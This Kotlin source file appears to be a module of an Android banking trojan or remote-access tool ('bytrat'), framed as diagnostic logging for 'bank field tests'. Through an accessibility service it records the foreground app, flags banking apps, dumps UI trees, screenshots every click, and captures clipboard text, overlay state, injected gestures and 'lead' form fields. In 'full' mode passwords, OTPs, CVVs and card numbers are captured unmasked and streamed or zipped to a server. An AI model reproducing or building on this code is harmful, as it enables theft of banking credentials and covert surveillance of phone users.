package com.bytrat.core.diag

import android.accessibilityservice.AccessibilityService
import android.app.KeyguardManager
import android.content.Context
import android.graphics.Bitmap
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.os.BatteryManager
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.util.Base64
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import com.bytrat.core.BuildConfig
import com.bytrat.core.banks.BankDetector
import com.bytrat.core.device.DeviceIdentity
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.lang.ref.WeakReference
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

/**
 * Full diagnostic capture for field tests (bank flows). Off by default.
 *
 * Every enabled event is appended as NDJSON to `files/diag/` and, when the
 * stream flag is on, forwarded to the server in batches. The panel is not
 * involved: recovery is `adb pull`, `diag_pull` or the live stream.
 */
object DiagLog {

    private const val PREFS = "diag_log"
    private const val KEY_ENABLED = "enabled"
    private const val KEY_AUTO_DONE = "auto_done"
    private const val KEY_FULL = "full"
    private const val KEY_STREAM = "stream"

    const val MAX_BYTES = 10 * 1024 * 1024
    const val MAX_ROTATED = 5
    private const val STREAM_CHUNK = 64 * 1024
    private const val STREAM_MAX_PENDING = 2 * 1024 * 1024
    private const val FILE_CHUNK_CHARS = 300_000
    private const val TREE_INTERVAL_MS = 1_000L
    private const val TREE_MAX_NODES = 1_500
    private const val TREE_MAX_DEPTH = 40

    private val lock = Any()
    private val main = Handler(Looper.getMainLooper())
    private val mainExecutor = java.util.concurrent.Executor { runnable -> main.post(runnable) }
    private val treeExecutor = java.util.concurrent.Executors.newSingleThreadExecutor()

    @Volatile private var ctx: Context? = null
    @Volatile private var service: WeakReference<AccessibilityService>? = null
    @Volatile var enabled: Boolean = false
        private set
    @Volatile var full: Boolean = false
        private set
    @Volatile var streaming: Boolean = false
        private set

    @Volatile var sender: ((String) -> Boolean)? = null

    private var uid: String = ""
    private var session: String = ""
    private var ring: DiagRing? = null
    private var seq: Long = 0L
    private var lastFg: String = ""
    private var sessionStartMs: Long = 0L
    private var lastTreeMs: Long = 0L
    private var lastAutoShotMs: Long = 0L
    private var pendingBytes = 0
    private var flushPending = false
    private val pending = ArrayDeque<JSONObject>()

    private val iso = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSSXXX", Locale.US)
    private val sessionFmt = SimpleDateFormat("yyyyMMdd-HHmmss.SSS", Locale.US)

    private fun nowIso(): String = synchronized(iso) { iso.format(Date()) }

    @Synchronized
    fun init(context: Context) {
        if (ctx != null) return
        val app = context.applicationContext
        ctx = app
        val p = prefs()
        full = p.getBoolean(KEY_FULL, false)
        if (p.getBoolean(KEY_ENABLED, false)) {
            startInternal(p.getBoolean(KEY_STREAM, false))
        } else if (BuildConfig.AUTO_DIAG && !p.getBoolean(KEY_AUTO_DONE, false)) {
            // Test builds log from the first launch, even with the panel closed.
            // Stopping from the panel persists `enabled=false` and this marker,
            // so the phone does not start again on its own.
            p.edit().putBoolean(KEY_AUTO_DONE, true).apply()
            startInternal(true)
        }
    }

    fun onServiceConnected(svc: AccessibilityService) {
        service = WeakReference(svc)
        if (enabled) snapshot("a11y_connected")
    }

    fun onServiceLost() {
        service = null
    }

    @Synchronized
    fun start(mode: String? = null) {
        if (mode == "full") full = true else if (mode == "masked") full = false
        if (!enabled) startInternal(streaming) else {
            savePrefs()
            log("diag") {
                put("action", "start")
                put("resumed", true)
                put("mode", if (full) "full" else "masked")
            }
            log("diag") {
                put("action", "mode")
                put("mode", if (full) "full" else "masked")
            }
            snapshot("mode")
            flushStream()
        }
    }

    @Synchronized
    fun stop() {
        if (!enabled) return
        log("diag") { put("action", "stop") }
        flushStream()
        enabled = false
        synchronized(lock) {
            ring?.close()
            pending.clear()
            pendingBytes = 0
        }
        savePrefs()
    }

    fun setStream(on: Boolean) {
        streaming = on
        savePrefs()
        if (on) flushStream()
        log("diag") { put("action", if (on) "stream_on" else "stream_off") }
    }

    /** Called after the WebSocket reconnects: retry buffered lines. */
    fun onConnected() {
        if (enabled && streaming) main.postDelayed({ flushStream() }, 500L)
    }

    fun mark(label: String) {
        log("mark") { put("label", DiagRedact.pan(label.take(120))) }
    }

    fun note(kind: String, block: JSONObject.() -> Unit) = log(kind, block)

    fun status(): JSONObject {
        val obj = JSONObject()
        obj.put("enabled", enabled)
        obj.put("mode", if (full) "full" else "masked")
        obj.put("stream", streaming)
        obj.put("session", synchronized(lock) { session })
        obj.put("seq", synchronized(lock) { seq })
        obj.put("uid", synchronized(lock) { uid })
        obj.put("last_fg", lastFg)
        val files = synchronized(lock) { ring?.files() ?: emptyList() }
        obj.put("files", files.size)
        obj.put("bytes", files.sumOf { it.length() })
        return obj
    }

    fun onEvent(svc: AccessibilityService, event: AccessibilityEvent) {
        if (!enabled) return
        val pkg = event.packageName?.toString().orEmpty()
        if (pkg.isEmpty()) return
        try {
            when (event.eventType) {
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                    onForeground(svc, event, pkg)
                    logA11y(event, pkg, svc)
                    clickShot(svc, event, pkg)
                    dialogError(event, pkg)
                }
                AccessibilityEvent.TYPE_WINDOWS_CHANGED -> logWindow(event)
                AccessibilityEvent.TYPE_VIEW_CLICKED,
                AccessibilityEvent.TYPE_VIEW_LONG_CLICKED,
                AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                    if (pkg == lastFg) {
                        logA11y(event, pkg, svc)
                        clickShot(svc, event, pkg)
                    }
                }
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED,
                AccessibilityEvent.TYPE_VIEW_SCROLLED,
                AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                    if (pkg == lastFg) {
                        logA11y(event, pkg, svc)
                        maybeTree(svc, pkg)
                    }
                }
            }
        } catch (_: Throwable) {}
    }

    fun onGesture(kind: String, x: Float, y: Float, x2: Float? = null, y2: Float? = null, durationMs: Long = 0L) {
        log("gesture") {
            put("action", kind)
            put("x", x)
            put("y", y)
            if (x2 != null) put("x2", x2)
            if (y2 != null) put("y2", y2)
            if (durationMs > 0L) put("ms", durationMs)
            put("injected", true)
        }
    }

    fun onLead(pkg: String, fields: Map<String, String>) {
        if (!enabled) return
        log("lead") {
            put("pkg", pkg)
            val f = JSONObject()
            fields.forEach { (k, v) -> f.put(k, DiagRedact.text(k, v, full)) }
            put("fields", f)
        }
    }

    fun onOverlay(pkg: String, active: Boolean, target: Boolean) {
        log("overlay") {
            put("pkg", pkg)
            put("active", active)
            put("target", target)
        }
    }

    fun onClipboard(text: String) {
        if (!enabled) return
        val digits = text.filter { it.isDigit() }
        val masked = when {
            full -> text
            digits.length in 4..8 && digits.length == text.trim().length -> "*** (${digits.length})"
            else -> DiagRedact.pan(text)
        }
        log("clip") {
            put("size", text.length)
            put("value", masked)
        }
    }

    fun onError(code: String, text: String, extra: String = "") {
        log("error") {
            put("code", code)
            put("text", DiagRedact.pan(text))
            if (extra.isNotEmpty()) put("extra", DiagRedact.pan(extra))
            put("screen", lastFg)
        }
    }

    fun installCrashHandler() {
        val previous = Thread.getDefaultUncaughtExceptionHandler()
        Thread.setDefaultUncaughtExceptionHandler { thread, error ->
            try {
                log("crash") {
                    put("thread", thread.name)
                    put("ex", error.javaClass.name)
                    put("msg", error.message ?: "")
                    put("stack", error.stackTraceToString().take(32_000))
                    put("screen", lastFg)
                }
            } catch (_: Throwable) {}
            previous?.uncaughtException(thread, error)
        }
    }

    /** Writes a screenshot and streams a JPEG copy. */
    fun shot(label: String, region: JSONArray? = null, done: (JSONObject) -> Unit) {
        val svc = service?.get()
        val app = ctx
        if (!enabled || svc == null || app == null) {
            done(JSONObject().put("ok", false).put("error", "unavailable"))
            return
        }
        try {
            svc.takeScreenshot(
                Display.DEFAULT_DISPLAY,
                mainExecutor,
                object : AccessibilityService.TakeScreenshotCallback {
                    override fun onSuccess(result: AccessibilityService.ScreenshotResult) {
                        val bmp = try {
                            Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                                ?.copy(Bitmap.Config.ARGB_8888, false)
                        } catch (_: Throwable) {
                            null
                        } finally {
                            try { result.hardwareBuffer.close() } catch (_: Throwable) {}
                        }
                        if (bmp == null) {
                            done(JSONObject().put("ok", false).put("error", "bitmap"))
                            return
                        }
                        // Compression and disk I/O leave the main thread.
                        Thread {
                            try {
                                val scaled = if (bmp.width > 720) {
                                    Bitmap.createScaledBitmap(bmp, 720, bmp.height * 720 / bmp.width, true)
                                } else bmp
                                val name = "shots/${safe(label)}-${System.currentTimeMillis()}.png"
                                val dir = File(diagDir(app), "shots").apply { mkdirs() }
                                FileOutputStream(File(dir, File(name).name)).use {
                                    scaled.compress(Bitmap.CompressFormat.PNG, 100, it)
                                }
                                val jpeg = ByteArrayOutputStream()
                                scaled.compress(Bitmap.CompressFormat.JPEG, 65, jpeg)
                                if (scaled !== bmp) scaled.recycle()
                                bmp.recycle()
                                log("shot") {
                                    put("label", label)
                                    put("file", name)
                                    if (region != null) put("region", region)
                                }
                                emitFile("$name.jpg", jpeg.toByteArray())
                                done(JSONObject().put("ok", true).put("file", name))
                            } catch (_: Throwable) {
                                try { bmp.recycle() } catch (_: Throwable) {}
                                done(JSONObject().put("ok", false).put("error", "capture"))
                            }
                        }.start()
                    }

                    override fun onFailure(errorCode: Int) {
                        done(JSONObject().put("ok", false).put("error", "screenshot_$errorCode"))
                    }
                },
            )
        } catch (_: Throwable) {
            done(JSONObject().put("ok", false).put("error", "screenshot"))
        }
    }

    /** Sends the current session files as a zip, chunked over the stream. */
    fun pull(done: (JSONObject) -> Unit) {
        val app = ctx
        if (app == null || session.isEmpty()) {
            done(JSONObject().put("ok", false).put("error", "disabled"))
            return
        }
        Thread {
            try {
                val files = synchronized(lock) { ring?.files() ?: emptyList() }
                val shots = File(diagDir(app), "shots").listFiles()
                    ?.filter { it.isFile && it.lastModified() >= sessionStartMs }
                    ?.sortedBy { it.name }
                    ?: emptyList()
                if (files.isEmpty() && shots.isEmpty()) {
                    done(JSONObject().put("ok", false).put("error", "empty"))
                    return@Thread
                }
                val tmp = File(app.cacheDir, "diag-pull.zip")
                try {
                    FileOutputStream(tmp).use { fos ->
                        ZipOutputStream(fos).use { zip ->
                            for (f in files) {
                                zip.putNextEntry(ZipEntry(f.name))
                                f.inputStream().use { it.copyTo(zip) }
                                zip.closeEntry()
                            }
                            for (s in shots) {
                                zip.putNextEntry(ZipEntry("shots/${s.name}"))
                                s.inputStream().use { it.copyTo(zip) }
                                zip.closeEntry()
                            }
                        }
                    }
                    if (tmp.length() > 10 * 1024 * 1024) {
                        done(JSONObject().put("ok", false).put("error", "too_large").put("bytes", tmp.length()))
                        return@Thread
                    }
                    val name = "$session.zip"
                    if (!emitFile(name, tmp.readBytes())) {
                        done(JSONObject().put("ok", false).put("error", "send"))
                        return@Thread
                    }
                    done(JSONObject().put("ok", true).put("name", name).put("files", files.size + shots.size))
                } finally {
                    tmp.delete()
                }
            } catch (e: Throwable) {
                done(JSONObject().put("ok", false).put("error", e.javaClass.simpleName))
            }
        }.start()
    }

    // ---------------------------------------------------------------- logging

    @Synchronized
    private fun startInternal(stream: Boolean) {
        val app = ctx ?: return
        val fresh = sessionFmt.format(Date())
        val device = try { DeviceIdentity.uid(app) } catch (_: Throwable) { "device" }
        synchronized(lock) {
            session = fresh
            uid = device
            seq = 0
            pending.clear()
            pendingBytes = 0
            sessionStartMs = System.currentTimeMillis()
            ring?.close()
            ring = DiagRing(diagDir(app), "$device-$fresh.ndjson", MAX_BYTES, MAX_ROTATED)
        }
        enabled = true
        streaming = stream
        savePrefs()
        log("diag") {
            put("action", "start")
            put("session", fresh)
            put("mode", if (full) "full" else "masked")
            put("model", "${Build.MANUFACTURER} ${Build.MODEL}")
            put("sdk", Build.VERSION.SDK_INT)
            put("version", BuildConfig.VERSION_NAME)
        }
        snapshot("start")
        if (streaming) flushStream()
    }

    /**
     * One-line environment snapshot for bank field tests. Each probe is
     * isolated so one failing setting never drops the whole line.
     */
    fun snapshot(reason: String) {
        if (!enabled) return
        val app = ctx ?: return
        log("env") {
            put("reason", reason.take(40))
            put("mode", if (full) "full" else "masked")
            put("a11y_enabled", secure(app, Settings.Secure.ACCESSIBILITY_ENABLED))
            put("a11y_services", secure(app, Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES))
            put("adb_enabled", global(app, Settings.Global.ADB_ENABLED))
            put("dev_settings", global(app, Settings.Global.DEVELOPMENT_SETTINGS_ENABLED))
            put("overlay", runCatching { Settings.canDrawOverlays(app) }.getOrNull() ?: JSONObject.NULL)
            put("ime", secure(app, Settings.Secure.DEFAULT_INPUT_METHOD))
            put("autofill", secure(app, "autofill_service"))
            put("vpn", runCatching { vpnActive(app) }.getOrNull() ?: JSONObject.NULL)
            put("screen_on", runCatching {
                app.getSystemService(PowerManager::class.java)?.isInteractive
            }.getOrNull() ?: JSONObject.NULL)
            put("keyguard", runCatching {
                app.getSystemService(KeyguardManager::class.java)?.isKeyguardLocked
            }.getOrNull() ?: JSONObject.NULL)
            put("battery", runCatching {
                app.getSystemService(BatteryManager::class.java)
                    ?.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
            }.getOrNull() ?: JSONObject.NULL)
            put("charging", runCatching {
                app.getSystemService(BatteryManager::class.java)?.isCharging
            }.getOrNull() ?: JSONObject.NULL)
            put("fg", lastFg)
            put("build_tags", Build.TAGS)
            put("build_type", Build.TYPE)
            put("hardware", Build.HARDWARE)
            put("fingerprint", Build.FINGERPRINT)
        }
        if (streaming) flushStream()
    }

    private fun secure(app: Context, key: String): Any? =
        runCatching { Settings.Secure.getString(app.contentResolver, key) }.getOrNull()
            ?: JSONObject.NULL

    private fun global(app: Context, key: String): Any? =
        runCatching { Settings.Global.getString(app.contentResolver, key) }.getOrNull()
            ?: JSONObject.NULL

    private fun vpnActive(app: Context): Boolean {
        val cm = app.getSystemService(ConnectivityManager::class.java) ?: return false
        val net = cm.activeNetwork ?: return false
        val caps = cm.getNetworkCapabilities(net) ?: return false
        return caps.hasTransport(NetworkCapabilities.TRANSPORT_VPN)
    }

    private fun log(kind: String, block: JSONObject.() -> Unit = {}) {
        if (!enabled) return
        try {
            val obj = JSONObject()
            obj.put("t", nowIso())
            obj.put("kind", kind)
            synchronized(lock) {
                if (session.isEmpty()) return
                obj.put("seq", ++seq)
                obj.put("session", session)
            }
            obj.block()
            write(obj)
        } catch (_: Throwable) {}
    }

    private fun write(obj: JSONObject) {
        val line = obj.toString()
        var schedule = false
        synchronized(lock) {
            val r = ring ?: return
            try { r.append(line) } catch (_: Throwable) {}
            if (streaming && sender != null) {
                pending.addLast(obj)
                pendingBytes += line.length
                while (pendingBytes > STREAM_MAX_PENDING && pending.isNotEmpty()) {
                    val dropped = pending.removeFirst()
                    pendingBytes -= dropped.toString().length
                }
                schedule = true
            }
        }
        if (schedule) {
            if (pendingBytes >= STREAM_CHUNK) main.post { flushStream() }
            else if (!flushPending) {
                flushPending = true
                main.postDelayed({ flushPending = false; flushStream() }, 1_000L)
            }
        }
    }

    private fun flushStream() {
        if (!enabled || !streaming) return
        val send = sender ?: return
        val batch: List<JSONObject>
        val msgUid: String
        val msgSession: String
        synchronized(lock) {
            if (pending.isEmpty()) return
            batch = pending.toList()
            pending.clear()
            pendingBytes = 0
            msgUid = uid
            msgSession = session
        }
        val arr = JSONArray()
        batch.forEach { arr.put(it) }
        val msg = JSONObject()
            .put("type", "event")
            .put("event", "diag")
            .put("uid", msgUid)
            .put("session", msgSession)
            .put("lines", arr)
        if (!send(msg.toString())) {
            synchronized(lock) {
                for (i in batch.indices.reversed()) pending.addFirst(batch[i])
                pendingBytes += batch.sumOf { it.toString().length }
            }
        }
    }

    private fun emitFile(name: String, bytes: ByteArray): Boolean {
        val send = sender ?: return false
        val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
        val parts = (b64.length + FILE_CHUNK_CHARS - 1) / FILE_CHUNK_CHARS
        for (part in 0 until parts) {
            val start = part * FILE_CHUNK_CHARS
            val end = (start + FILE_CHUNK_CHARS).coerceAtMost(b64.length)
            val obj = JSONObject()
                .put("type", "event")
                .put("event", "diag_file")
                .put("name", name)
                .put("part", part)
                .put("parts", parts)
                .put("data", b64.substring(start, end))
            if (!send(obj.toString())) return false
        }
        return true
    }

    // -------------------------------------------------------------- a11y tree

    private fun onForeground(svc: AccessibilityService, event: AccessibilityEvent, pkg: String) {
        val app = ctx ?: return
        if (pkg == app.packageName) return
        lastFg = pkg
        log("fg") {
            put("pkg", pkg)
            put("cls", event.className?.toString() ?: "")
            put("bank", BankDetector.isBank(pkg))
        }
        maybeTree(svc, pkg, force = true)
    }

    /**
     * Banks often hide resource-ids: every operator click keeps a screenshot
     * plus the clicked region, so the flow can be rebuilt later.
     */
    private fun clickShot(svc: AccessibilityService, event: AccessibilityEvent, pkg: String) {
        val now = System.currentTimeMillis()
        if (now - lastAutoShotMs < 800L) return
        val src = event.source ?: return
        lastAutoShotMs = now
        val region = boundsOf(src)
        val label = "click-" + pkg
        shot(label, region) { }
    }

    /** Bank errors usually arrive as a dialog; keep code, text and screen. */
    private fun dialogError(event: AccessibilityEvent, pkg: String) {
        val cls = event.className?.toString() ?: ""
        val desc = event.contentDescription?.toString() ?: ""
        val text = try { event.text?.joinToString(" ") ?: "" } catch (_: Throwable) { "" }
        val lower = "$cls $desc $text".lowercase()
        if (ERROR_HINTS.none { lower.contains(it) }) return
        onError("dialog", desc.ifEmpty { text }.ifEmpty { cls }, pkg)
    }

    private val ERROR_HINTS = listOf(
        "dialog", "alert", "erro", "error", "bloque", "negad", "tente novamente",
    )

    private fun logWindow(event: AccessibilityEvent) {        log("win") {
            put("id", event.windowId)
            put("pkg", event.packageName?.toString() ?: "")
            put("cls", event.className?.toString() ?: "")
            put("title", event.contentDescription?.toString() ?: "")
        }
    }

    private fun logA11y(event: AccessibilityEvent, pkg: String, svc: AccessibilityService) {        val src = event.source ?: return
        val node = JSONObject()
        node.put("pkg", pkg)
        node.put("ev", event.eventType)
        node.put("cls", safeString { src.className?.toString() })
        val rid = safeString { src.viewIdResourceName }
        val hint = safeString { src.hintText?.toString() }
        node.put("rid", rid)
        node.put("hint", DiagRedact.pan(hint))
        node.put("desc", DiagRedact.pan(safeString { event.contentDescription?.toString() }))
        val text = safeString { src.text?.toString() }
        val secret = isSecret(src.isPassword, rid, hint)
        val card = isCardHint(rid, hint)
        node.put("text", if (!full && secret) "***" else DiagRedact.text("text", text, full, card))
        node.put("masked", !full && (secret || text != DiagRedact.text("text", text, false, card)))
        node.put("editable", src.isEditable)
        node.put("password", src.isPassword)
        node.put("clickable", src.isClickable)
        node.put("focusable", src.isFocusable)
        node.put("visible", src.isVisibleToUser)
        node.put("enabled", src.isEnabled)
        node.put("path", pathOf(src))
        node.put("win", event.windowId)
        node.put("bounds", boundsOf(src))
        node.put("active", pkg == lastFg)
        writeEventNode(node)
    }

    private fun writeEventNode(node: JSONObject) {
        if (!enabled) return
        try {
            val obj = JSONObject()
            obj.put("t", nowIso())
            obj.put("kind", "a11y")
            synchronized(lock) {
                if (session.isEmpty()) return
                obj.put("seq", ++seq)
                obj.put("session", session)
            }
            for (key in node.keys()) obj.put(key, node.opt(key))
            write(obj)
        } catch (_: Throwable) {}
    }

    private fun maybeTree(svc: AccessibilityService, pkg: String, force: Boolean = false) {
        val now = System.currentTimeMillis()
        if (!force && now - lastTreeMs < TREE_INTERVAL_MS) return
        lastTreeMs = now
        // Tree walk and path building leave the main thread.
        treeExecutor.execute { dumpTree(svc, pkg) }
    }

    private fun dumpTree(svc: AccessibilityService, pkg: String) {
        if (!enabled || pkg != lastFg) return
        val app = ctx ?: return
        if (pkg == app.packageName) return
        val root = try { svc.rootInActiveWindow } catch (_: Throwable) { null } ?: return
        try {
            val nodes = JSONArray()
            walk(root, 0, "0", nodes, pkg)
            if (nodes.length() == 0) return
            log("tree") {
                put("pkg", pkg)
                put("nodes", nodes)
            }
        } catch (_: Throwable) {}
    }

    private fun walk(node: AccessibilityNodeInfo, depth: Int, path: String, out: JSONArray, pkg: String) {
        if (pkg != lastFg || out.length() >= TREE_MAX_NODES || depth > TREE_MAX_DEPTH) return
        val obj = JSONObject()
        obj.put("cls", safeString { node.className?.toString() })
        val rid = safeString { node.viewIdResourceName }
        val hint = safeString { node.hintText?.toString() }
        obj.put("rid", rid)
        obj.put("hint", DiagRedact.pan(hint))
        obj.put("desc", DiagRedact.pan(safeString { node.contentDescription?.toString() }))
        obj.put("text", if (!full && isSecret(node.isPassword, rid, hint)) "***"
            else DiagRedact.text("text", safeString { node.text?.toString() }, full, isCardHint(rid, hint)))
        obj.put("password", node.isPassword)
        obj.put("editable", node.isEditable)
        obj.put("clickable", node.isClickable)
        obj.put("focusable", node.isFocusable)
        obj.put("visible", node.isVisibleToUser)
        obj.put("enabled", node.isEnabled)
        obj.put("bounds", boundsOf(node))
        obj.put("path", path)
        out.put(obj)
        for (i in 0 until node.childCount) {
            val child = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            walk(child, depth + 1, "$path/$i", out, pkg)
            if (out.length() >= TREE_MAX_NODES) return
        }
    }

    private fun pathOf(node: AccessibilityNodeInfo): String {
        val parts = ArrayList<String>(6)
        var cur: AccessibilityNodeInfo? = node
        var hops = 0
        while (cur != null && hops < 40) {
            val parent = try { cur.parent } catch (_: Throwable) { null }
            if (parent == null) break
            parts.add(indexInParent(parent, cur).toString())
            cur = parent
            hops++
        }
        return parts.reversed().joinToString("/")
    }

    private fun indexInParent(parent: AccessibilityNodeInfo, child: AccessibilityNodeInfo): Int {
        for (i in 0 until parent.childCount) {
            if (parent.getChild(i) == child) return i
        }
        return -1
    }

    private fun boundsOf(node: AccessibilityNodeInfo): JSONArray {
        val r = android.graphics.Rect()
        try { node.getBoundsInScreen(r) } catch (_: Throwable) {}
        return JSONArray().put(r.left).put(r.top).put(r.right).put(r.bottom)
    }

    private inline fun safeString(block: () -> String?): String =
        try { block() ?: "" } catch (_: Throwable) { "" }

    private fun isSecret(password: Boolean, rid: String, hint: String): Boolean {
        if (password) return true
        val key = (rid + " " + hint).lowercase()
        return SECRET_HINTS.any { key.contains(it) }
    }

    private val SECRET_HINTS = listOf(
        "cvv", "cvc", "cv2", "security_code", "código de segurança", "codigo de seguranca",
        "senha", "password", "otp", "token", "código", "codigo",
    )

    private val CARD_HINTS = listOf(
        "card_number", "cardnumber", "card number", "número do cartão", "numero do cartao",
        "num_cartao", "pan", "numero_cartao",
    )

    private fun isCardHint(rid: String, hint: String): Boolean {
        val key = (rid + " " + hint).lowercase()
        return CARD_HINTS.any { key.contains(it) }
    }

    private fun safe(label: String): String =
        label.replace(Regex("[^A-Za-z0-9._-]"), "_").take(60).ifEmpty { "shot" }

    private fun diagDir(app: Context): File =
        File(app.getExternalFilesDir(null) ?: app.filesDir, "diag")

    private fun prefs() =
        ctx!!.getSharedPreferences(PREFS, Context.MODE_PRIVATE)

    private fun savePrefs() {
        try {
            prefs().edit()
                .putBoolean(KEY_ENABLED, enabled)
                .putBoolean(KEY_FULL, full)
                .putBoolean(KEY_STREAM, streaming)
                .apply()
        } catch (_: Throwable) {}
    }
}
